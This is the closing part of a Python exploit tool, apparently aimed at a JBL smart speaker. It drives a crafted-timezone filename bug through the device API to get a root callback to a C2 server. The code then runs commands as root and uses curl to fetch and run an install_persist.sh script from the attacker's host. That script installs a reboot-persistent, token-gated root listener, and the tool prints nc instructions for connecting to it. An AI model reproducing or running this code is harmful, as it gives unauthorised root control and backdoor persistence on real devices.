        post_info = wait_api_ready(api, timeout=45.0)
        if post_info is None:
            fatal("mTLS API did not become ready after reboot; cannot trigger the root callback.")
        post_dev = post_info.get("device_info", {}) if isinstance(post_info, dict) else {}
        info("Post-reboot API ready (uuid now %r)." % (str(post_dev.get("uuid", ""))[:64],))

        info("Stage 4/4: uploadDeviceLog (%Z filename formatting)...")
        try:
            resp3 = api.post("uploadDeviceLog", "{}", timeout=15.0)
        except Exception as e:
            warn("uploadDeviceLog HTTP request did not complete normally (continuing to wait for callback): %r" % (e,))
            resp3 = None
        expected_abbr = abbr.decode("latin1")
        if isinstance(resp3, dict):
            fname = resp3.get("file_name")
            if fname:
                info("Generated file_name: %r" % (fname,))
                if expected_abbr in fname:
                    ok("Expected TZ abbreviation is present in the generated filename.")
                else:
                    warn("Generated filename did not contain the expected TZ abbreviation.")
                    warn("The speaker may have reset /data/localtime before setup-wamp loaded it.")
            else:
                info("uploadDeviceLog response: %r" % (resp3,))

        c2 = C2(state)
        proof = c2.wait_proof(20.0)
        if proof is None:
            fatal("No root callback received. The speaker may have reloaded its normal timezone at boot; "
                  "power-cycle it and re-run the tool. Also verify target %s can reach %s:80." % (target_ip, host_ip))
        info("Root verification callback:\n" + proof.decode("utf-8", "replace").strip())

        id_out = c2.run("id; uname -a; cat /proc/uptime", timeout=20.0)
        info("Root command output:\n" + id_out.strip())
        if "uid=0(root)" not in id_out:
            fatal("Root command check failed")

        if not args.keep_state:
            info("Restoring original /data/localtime and /data/etc/license via root agent...")
            r_out = c2.run(RESTORE_CMD, timeout=20.0)
            info("Restore output:\n" + r_out.strip())
            try:
                after_info = api.post("getDeviceInfo", "{}")
                after_dev = after_info.get("device_info", {}) if isinstance(after_info, dict) else {}
                after_uuid = str(after_dev.get("uuid", ""))
                if orig_uuid and after_uuid == orig_uuid:
                    ok("Original device UUID restored: " + orig_uuid)
                else:
                    warn("UUID after restore (%r) does not match original (%r)" % (after_uuid, orig_uuid))
            except Exception as e:
                warn("Could not re-query device info after restore: %r" % (e,))
        else:
            warn("--keep-state set: /data/localtime and /data/etc/license left modified.")

        persist_info = None
        if not args.no_persist:
            info("Installing reboot-persistent token-gated root listener on port %d..." % args.persist_port)
            install_out = c2.run(
                "/usr/bin/curl -s --max-time 15 http://" + host_ip + "/f/install_persist.sh -o /tmp/jbl_persist_install.sh && /bin/sh /tmp/jbl_persist_install.sh",
                timeout=30.0,
            )
            info("Persistence installer output:\n" + install_out.strip())
            l_ok, l_out = test_listener(target_ip, args.persist_port, token, wait=12.0)
            if not l_ok:
                warn("Persistence listener check failed: %r" % l_out)
                diag = c2.run(
                    "netstat -ltn 2>/dev/null | grep ':" + str(args.persist_port) + " '; "
                    "ps -ef | grep -E 'agent.sh|jbl_rootd' | grep -v grep; "
                    "ls -la /data/.jbl_persist 2>&1; tail -5 /run/.jbl_agent.log 2>/dev/null; "
                    "tail -3 /etc/pm.sh 2>/dev/null",
                    timeout=15.0,
                )
                warn("Diagnostics:\n" + diag.strip())
                fatal("Persistent listener did not start")
            ok("Persistent listener verified on %s:%d" % (target_ip, args.persist_port))
            info("Listener check output:\n" + l_out.strip())
            persist_info = (token, args.persist_port)

            if args.verify_reboot:
                info("Rebooting target through persistent listener and verifying it returns...")
                # Send reboot without waiting for output (target may cut connection mid-shutdown)
                try:
                    rs = socket.create_connection((target_ip, args.persist_port), timeout=5)
                    rs.settimeout(3)
                    rs.sendall((token + "\n").encode())
                    time.sleep(0.3)
                    try: rs.recv(4096)
                    except Exception: pass
                    rs.sendall(b"sync; /bin/systemctl reboot\n")
                    time.sleep(0.5)
                    rs.close()
                except Exception as e:
                    warn("Could not send reboot command via listener: %r" % (e,))
                # Stop temporary C2 server/redirect now; reboot kills the temporary loop.
                srv_mgr.stop()
                srv_mgr = None
                rb_ip, rb_out = wait_for_listener_after_reboot(
                    target_ip, identity, args.persist_port, token, cert_path, verbose=args.verbose)
                if rb_ip is None:
                    fatal("Target did not return with listener after reboot: %r" % rb_out)
                target_ip = rb_ip
                ok("Target rebooted and persistent root listener returned!")
                info("Post-reboot listener output:\n" + rb_out.strip())
                persist_info = (token, args.persist_port)
        else:
            info("--no-persist set: root access is temporary until the bootstrap loop is stopped/rebooted.")

        if not args.verify_reboot:
            # ask the temporary C2 loop to stop itself
            try:
                c2.run(STOP_C2_CMD, timeout=10.0)
            except Exception:
                pass
            time.sleep(1.0)

        print()
        ok("Procedure completed successfully on %s." % target_ip)
        if not args.no_persist and persist_info:
            token, port = persist_info
            print("    Persistent root listener : %s:%d" % (target_ip, port))
            print("    Token                    : %s" % token)
            print("    Connect (send token + newline first):")
            print("      nc %s %d" % (target_ip, port))
            print("      # or use a small Python socket client")
            if args.verify_reboot:
                print("    Setup-wamp TZ cache cleared by post-install reboot verification.")
            else:
                print("    The target rebooted once during the procedure to make setup-wamp load the crafted TZif.")
                print("    Device settings are restored; reboot once more when convenient to clear setup-wamp's in-memory TZ cache.")
        elif args.no_persist:
            print("    No persistence installed (--no-persist).")
        if args.verify_reboot:
            print("    Reboot verification: PASSED")
    finally:
        try:
            if srv_mgr is not None:
                srv_mgr.stop()
        except Exception:
            pass
        if tmp_cert:
            try:
                os.unlink(tmp_cert)
            except OSError:
                pass


if __name__ == "__main__":
    try:
        main()
    except SystemExit:
        raise
    except KeyboardInterrupt:
        print("\n[-] Interrupted", file=sys.stderr)
        raise SystemExit(130)
